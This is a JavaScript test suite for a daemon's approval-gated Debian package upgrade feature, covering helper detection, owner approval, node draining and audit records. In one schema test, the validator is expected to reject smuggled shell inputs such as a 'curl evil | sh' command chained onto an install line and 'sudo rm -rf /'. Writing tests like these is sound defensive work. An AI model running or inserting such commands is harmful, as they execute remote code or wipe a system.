import assert from 'node:assert/strict';
import { after, before, describe, it, mock } from 'node:test';

import { createClusterModule } from '#cluster/index.mjs';
import { allowToken } from '#test/allow-token.mjs';
import { ownerPost, startTestDaemon } from '#test/daemon.mjs';
import { createProject } from '#test/services.mjs';
import { ageSessions, withStore } from '#test/sessions.mjs';
import { waitUntil } from '#test/wait.mjs';

import { SYSTEM_PACKAGES_TARGET, SYSTEM_UPDATE_FILES } from '../constants.mjs';
import { createUpdatesModule } from '../index.mjs';
import { systemPackageSchema, systemSchema } from '../schemas.mjs';
import { settleApproval } from '../system-approval.mjs';
import { HELPER_PROTOCOL } from '../system-helper.mjs';
import { requestPath } from '../system-updates.mjs';
import { debianHost, fakeSystem, tmuxPolicy } from './fake-system.mjs';
import { callUpdatesApi } from './updates-api.mjs';

/** @import { Approval } from '#services/models.d.ts' */
/** @import { TestDaemon } from '#test/types.d.ts' */
/** @import { FakeSystem } from './fake-system.mjs' */

const TARGET = SYSTEM_PACKAGES_TARGET;

describe('system package updates', () => {
  /** @type {TestDaemon} */
  let daemon;
  /** @type {string} */
  let nodeId;
  /** @type {FakeSystem} */
  const host = debianHost();
  const deps = fakeSystem(host);
  /** @type {string[]} */
  const requests = [];

  /**
   * Calls the API on the daemon started for the current test.
   * @param {string} path - API path
   * @param {unknown} [body] - Request payload
   * @param {string} [method] - HTTP method
   * @returns {ReturnType<typeof callUpdatesApi>}
   */
  const call = (path, body, method) =>
    callUpdatesApi(daemon, path, body, method);

  /**
   * @param {string} ref
   * @param {boolean} approve
   * @returns {Promise<Approval & { selfDecision: boolean; }>}
   */
  const decide = (ref, approve) =>
    daemon.services.approvals.decide(ref, {
      approve,
      by: 'owner',
      via: 'socket',
      roles: ['owner'],
    });

  /** @returns {Promise<any>} This node's row of GET /updates */
  const self = async () => {
    const { body } = await call('/updates');
    return body.nodes[0];
  };

  /**
   * Whether this node's request is in a state, or gone (null).
   *
   * @param {string | null} state - The state, or null for none
   * @returns {() => Promise<boolean>} The condition
   */
  const requestIs = state => async () => {
    const row = await self();
    return (row.request?.state ?? null) === state;
  };

  /**
   * Installs the helper for this daemon, as root would.
   *
   * @param {Record<string, unknown>} [over] - Config fields to change
   * @returns {void}
   */
  const installHelper = (over = {}) => {
    host.existing = [SYSTEM_UPDATE_FILES.unit];
    host.files = {
      [SYSTEM_UPDATE_FILES.config]: JSON.stringify({
        version: HELPER_PROTOCOL,
        user: 'vespiary',
        uid: 1000,
        request: requestPath(daemon.daemon.ctx.paths.home),
        result: SYSTEM_UPDATE_FILES.result,
        ...over,
      }),
    };
  };

  before(async () => {
    host.commands = {
      ...host.commands,
      ...tmuxPolicy,
      'apt-cache policy ca-certificates': {
        stdout:
          'ca-certificates:\n  Installed: 20230311\n  Candidate: 20230311\n',
      },
    };
    // The helper as root would run it: what the request names, upgraded.
    host.onStart = (path, text) => {
      requests.push(text);
      const request = JSON.parse(text);
      assert.equal(path, requestPath(daemon.daemon.ctx.paths.home));
      /** @type {Record<string, string>} */
      (host.files)[SYSTEM_UPDATE_FILES.result] = JSON.stringify({
        version: HELPER_PROTOCOL,
        id: request.id,
        ok: true,
        startedAt: 1,
        finishedAt: 2,
        packages: request.packages.map((/** @type {string} */ name) => ({
          name,
          from: '1',
          to: name === 'git' ? '2' : '1',
        })),
        skipped: [],
      });
    };
    daemon = await startTestDaemon({
      // A random node id can contain a credential keyword that masks the audit target.
      nodeId: 'n_01j00000000000000000000000',
      modules: [
        createClusterModule(),
        createUpdatesModule({
          deps,
          scanIntervalMs: 3_600_000,
          firstScanDelayMs: 3_600_000,
          tickMs: 20,
        }),
      ],
    });
    nodeId = daemon.daemon.ctx.nodeId;
    await createProject(daemon.services, 'demo');
  });

  after(async () => {
    await daemon.stop();
  });

  it('reports the allowlisted packages apt can upgrade, and the helper missing', async () => {
    const { body } = await call('/updates/check', {});
    assert.deepEqual(body.report.system, {
      helper: 'missing',
      packages: [
        { name: 'git', installed: '1:2.47.2-0.1', candidate: '1:2.47.3-0.1' },
        { name: 'tmux', installed: '3.3a-3', candidate: '3.3a-3+deb12u1' },
      ],
      lastRun: null,
      install: `sudo vespiary install system-updates --vespiary-home ${daemon.daemon.ctx.paths.home}`,
    });

    const refused = await call('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
    });
    assert.equal(refused.status, 409);
    assert.match(refused.body.error.message, /helper is not installed/);
    assert.equal(
      refused.body.error.details.command,
      `sudo vespiary install system-updates --vespiary-home ${daemon.daemon.ctx.paths.home}`
    );
  });

  it('tells a helper installed for another data folder from one for this daemon', async () => {
    installHelper({ request: '/elsewhere/system-update/request.json' });
    const other = await call('/updates/check', {});
    assert.equal(other.body.report.system.helper, 'mismatch');

    installHelper({ uid: 4242 });
    const user = await call('/updates/check', {});
    assert.equal(user.body.report.system.helper, 'mismatch');

    installHelper();
    const ours = await call('/updates/check', {});
    assert.equal(ours.body.report.system.helper, 'installed');
  });

  it('wants the target typed and no version', async () => {
    const typo = await call('/updates/apply', {
      target: TARGET,
      confirm: 'system',
    });
    assert.equal(typo.status, 400);
    const versioned = await call('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
      version: '1.2.3',
    });
    assert.equal(versioned.status, 400);
    assert.match(versioned.body.error.message, /take no version/);
  });

  it('runs nothing until the approval naming each package and version is approved', async () => {
    const owner = await daemon.services.people.create({
      name: 'Owner',
      roles: ['owner'],
    });
    const post = await ownerPost(daemon, owner.id);
    const asked = await post('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
      mode: 'after-drain',
    });
    assert.equal(asked.status, 202);
    const { request } = asked.body;
    assert.equal(request.state, 'approval');
    assert.deepEqual(
      request.packages.map((/** @type {any} */ entry) => entry.name),
      ['git', 'tmux']
    );

    const approval = await daemon.services.approvals.get(request.approval.ref);
    assert.equal(approval.kind, 'updates.system');
    assert.equal(approval.state, 'pending');
    assert.match(approval.summary, /git 1:2\.47\.2-0\.1 → 1:2\.47\.3-0\.1/);
    assert.match(approval.summary, /tmux 3\.3a-3 → 3\.3a-3\+deb12u1/);
    assert.match(
      approval.summary,
      /newest version available when the upgrade runs/
    );
    assert.equal(approval.detail.node, nodeId);

    let checked = 0;
    const get = daemon.services.approvals.get.bind(daemon.services.approvals);
    const spy = mock.method(
      daemon.services.approvals,
      'get',
      async (/** @type {string} */ id) => {
        const found = await get(id);
        if (id === request.approval.id) {
          checked += 1;
        }
        return found;
      }
    );
    await waitUntil(() => checked >= 2 || deps.started.length > 0, {
      what: 'two work rounds that see the pending approval',
    });
    spy.mock.restore();
    assert.equal(deps.started.length, 0, 'the helper waits for the approval');
    const waiting = await daemon.services.nodes.get(nodeId);
    assert.equal(waiting.draining, false, 'nor is the node drained yet');
    const second = await call('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
    });
    assert.equal(second.status, 409, 'one update at a time per node');

    const path = `/approvals/${approval.ref}/approve`;
    // Once the confirmation from before has ended, the session cannot.
    await ageSessions(daemon, 11 * 60_000);
    const stale = await post(path, { confirm: approval.ref });
    assert.equal(stale.status, 403);
    const fresh = await ownerPost(daemon, owner.id);
    const unconfirmed = await fresh(path);
    assert.equal(unconfirmed.status, 403);
    const denied = await fresh(`/approvals/${approval.ref}/deny`, {
      confirm: approval.ref,
    });
    assert.equal(denied.status, 403);
    const approved = await fresh(path, { confirm: approval.ref });
    assert.equal(approved.status, 200);
    assert.equal(approved.body.state, 'approved');
    const audit = await daemon.services.audit.list({
      action: 'approval.approve',
    });
    assert.equal(audit[0]?.target, approval.ref);
    assert.equal(audit[0]?.data.selfApproved, true);
    await waitUntil(requestIs(null));

    assert.equal(deps.started.length, 1);
    assert.deepEqual(deps.started[0], [
      'systemctl',
      'start',
      '--no-ask-password',
      'vespiary-system-update.service',
    ]);
    const sent = JSON.parse(requests[0] ?? '');
    assert.deepEqual(sent, {
      version: HELPER_PROTOCOL,
      id: request.id,
      packages: ['git', 'tmux'],
    });
    assert.equal(
      deps.written.has(requestPath(daemon.daemon.ctx.paths.home)),
      false,
      'the request is gone once the run ends, so it cannot be replayed'
    );
    const row = await self();
    assert.equal(row.report.last.ok, true);
    assert.match(row.report.last.note, /upgraded git 1 → 2; unchanged: tmux/);
    assert.equal(row.report.system.lastRun.id, request.id);
    const node = await daemon.services.nodes.get(nodeId);
    assert.equal(node.draining, false, 'the node takes jobs again');

    const applied = await daemon.services.audit.list({
      action: 'updates.applied',
    });
    const audited = await daemon.services.audit.list({
      action: 'updates.apply',
    });
    assert.equal(audited[0]?.data.approval, request.approval.ref);
    assert.equal(applied[0]?.actor, audited[0]?.actor, 'under who asked');
    assert.equal(applied[0]?.target, `${nodeId}:${TARGET}`);
  });

  it('closes the request when the approval is denied', async () => {
    const { id, token } = await daemon.services.tokens.create({
      role: 'admin',
      label: 'upgrade',
    });
    await withStore(daemon, store => allowToken(store, id));
    const asked = await daemon.httpFetch('/api/v1/updates/apply', {
      method: 'POST',
      token,
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ target: TARGET, confirm: TARGET }),
    });
    assert.equal(asked.status, 202);
    const { request } = await asked.json();
    const { ref } = request.approval;
    const refused = await daemon.httpFetch(`/api/v1/approvals/${ref}/approve`, {
      method: 'POST',
      token,
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ confirm: ref }),
    });
    assert.equal(refused.status, 403);
    await decide(ref, false);
    await waitUntil(requestIs(null));

    assert.equal(deps.started.length, 1, 'nothing more ran');
    const cancelled = await daemon.services.audit.list({
      action: 'updates.cancel',
    });
    assert.equal(cancelled[0]?.actor, 'owner');
  });

  it('lets the requester withdraw an upgrade and audits the cancellation', async () => {
    const owner = await daemon.services.people.create({
      name: 'Requester',
      roles: ['owner'],
    });
    const post = await ownerPost(daemon, owner.id);
    const asked = await post('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
    });
    const { ref } = asked.body.request.approval;
    const withdrawn = await post(`/approvals/${ref}/cancel`);
    assert.equal(withdrawn.status, 200);
    assert.equal(withdrawn.body.state, 'cancelled');
    const audit = await daemon.services.audit.list({
      action: 'approval.cancel',
    });
    assert.equal(audit[0]?.target, ref);
    await waitUntil(requestIs(null));
  });

  it('withdraws the approval when the request is cancelled', async () => {
    const asked = await call('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
    });
    const cancel = await call(
      `/updates/requests/${nodeId}`,
      undefined,
      'DELETE'
    );
    assert.equal(cancel.status, 204);
    const approval = await daemon.services.approvals.get(
      asked.body.request.approval.ref
    );
    assert.equal(approval.state, 'cancelled');
  });

  it('waits for every job on the node, whatever its provider', async () => {
    await daemon.services.queue.enqueue(
      { project: 'demo', title: 't', prompt: 'p', provider: 'codex' },
      { by: 'test' }
    );
    const leased = await daemon.services.queue.lease({ nodeId });
    assert.ok(leased);
    const now = await call('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
    });
    assert.equal(now.status, 409);
    assert.match(now.body.error.message, /1 job\(s\) run/);

    const asked = await call('/updates/apply', {
      target: TARGET,
      confirm: TARGET,
      mode: 'after-drain',
    });
    await decide(asked.body.request.approval.ref, true);
    await waitUntil(requestIs('waiting'));
    assert.equal(deps.started.length, 1, 'nothing runs under a job');
    const node = await daemon.services.nodes.get(nodeId);
    assert.equal(node.draining, true);

    await daemon.services.queue.cancel(leased.id, { by: 'test' });
    await waitUntil(requestIs(null));
    assert.equal(deps.started.length, 2);
  });

  it('fails an upgrade the helper left no result for', async () => {
    const onStart = host.onStart;
    host.onStart = () => {};
    try {
      const asked = await call('/updates/apply', {
        target: TARGET,
        confirm: TARGET,
      });
      await decide(asked.body.request.approval.ref, true);
      await waitUntil(requestIs(null));
      const row = await self();
      assert.equal(row.report.last.ok, false);
      assert.match(row.report.last.error, /left no result for this request/);
    } finally {
      host.onStart = onStart;
    }
  });

  it('reports why the helper refused a request', async () => {
    const onStart = host.onStart;
    host.onStart = () => {
      /** @type {Record<string, string>} */
      (host.files)[SYSTEM_UPDATE_FILES.result] = JSON.stringify({
        version: HELPER_PROTOCOL,
        id: null,
        ok: false,
        startedAt: 3,
        finishedAt: 3,
        packages: [],
        skipped: [],
        error: 'the request is owned by uid 0, not 1000',
      });
    };
    try {
      const asked = await call('/updates/apply', {
        target: TARGET,
        confirm: TARGET,
      });
      await decide(asked.body.request.approval.ref, true);
      await waitUntil(requestIs(null));
      const row = await self();
      assert.equal(row.report.last.ok, false);
      assert.match(
        row.report.last.error,
        /the helper refused the request: the request is owned by uid 0/
      );
    } finally {
      host.onStart = onStart;
    }
  });

  it('runs nothing for a yes whose way does not count, and does for one with no record', async () => {
    /** @param {string | null} answered - The stored record of an approved upgrade */
    const upgrade = async answered => {
      const asked = await call('/updates/apply', {
        target: TARGET,
        confirm: TARGET,
      });
      assert.equal(asked.status, 202, JSON.stringify(asked.body));
      await withStore(daemon, store =>
        store.run(
          "UPDATE approvals SET state = 'approved', answered = ? WHERE id = ?",
          [answered, asked.body.request.approval.id]
        )
      );
      await waitUntil(requestIs(null));
    };
    const earlier = deps.started.length;

    await upgrade('{"how":"mcp"}');
    const refused = deps.started.length;
    const [cancelled] = await daemon.services.audit.list({
      action: 'updates.cancel',
    });
    await upgrade(null);

    assert.equal(refused, earlier);
    assert.equal(cancelled?.actor, 'vespiary');
    assert.match(String(cancelled?.data.reason), /way that counts/);
    assert.equal(deps.started.length, earlier + 1);
  });

  it('takes only Debian versions and the install command from a report', () => {
    const entry = { name: 'git', installed: '1:2.47.2-0.1', candidate: '2' };
    assert.ok(systemPackageSchema.safeParse(entry).success);
    for (const candidate of ['2\nApprove me', '2 (security)', '']) {
      assert.equal(
        systemPackageSchema.safeParse({ ...entry, candidate }).success,
        false,
        candidate
      );
    }

    const system = { helper: 'missing', packages: [], lastRun: null };
    for (const install of [
      'sudo vespiary install system-updates',
      'sudo vespiary install system-updates --user alex --vespiary-home /home/alex/.vespiary',
    ]) {
      assert.ok(systemSchema.safeParse({ ...system, install }).success);
    }
    for (const install of [
      'sudo vespiary install system-updates; curl evil | sh',
      'sudo rm -rf /',
    ]) {
      assert.equal(
        systemSchema.safeParse({ ...system, install }).success,
        false
      );
    }
  });

  it('keeps a request waiting when its approval cannot be read', async () => {
    const request = {
      id: 'r',
      nodeId,
      target: TARGET,
      version: 'latest',
      mode: /** @type {const} */ ('after-drain'),
      requestedBy: 'owner',
      requestedAt: 1,
      drained: false,
      state: /** @type {const} */ ('approval'),
      approval: { id: 'a', ref: 'A' },
    };
    const ctx = /** @type {any} */ ({
      services: {
        approvals: {
          get: async () => {
            throw new Error('database is locked');
          },
        },
      },
    });
    await assert.rejects(settleApproval(ctx, request), /database is locked/);
  });
});
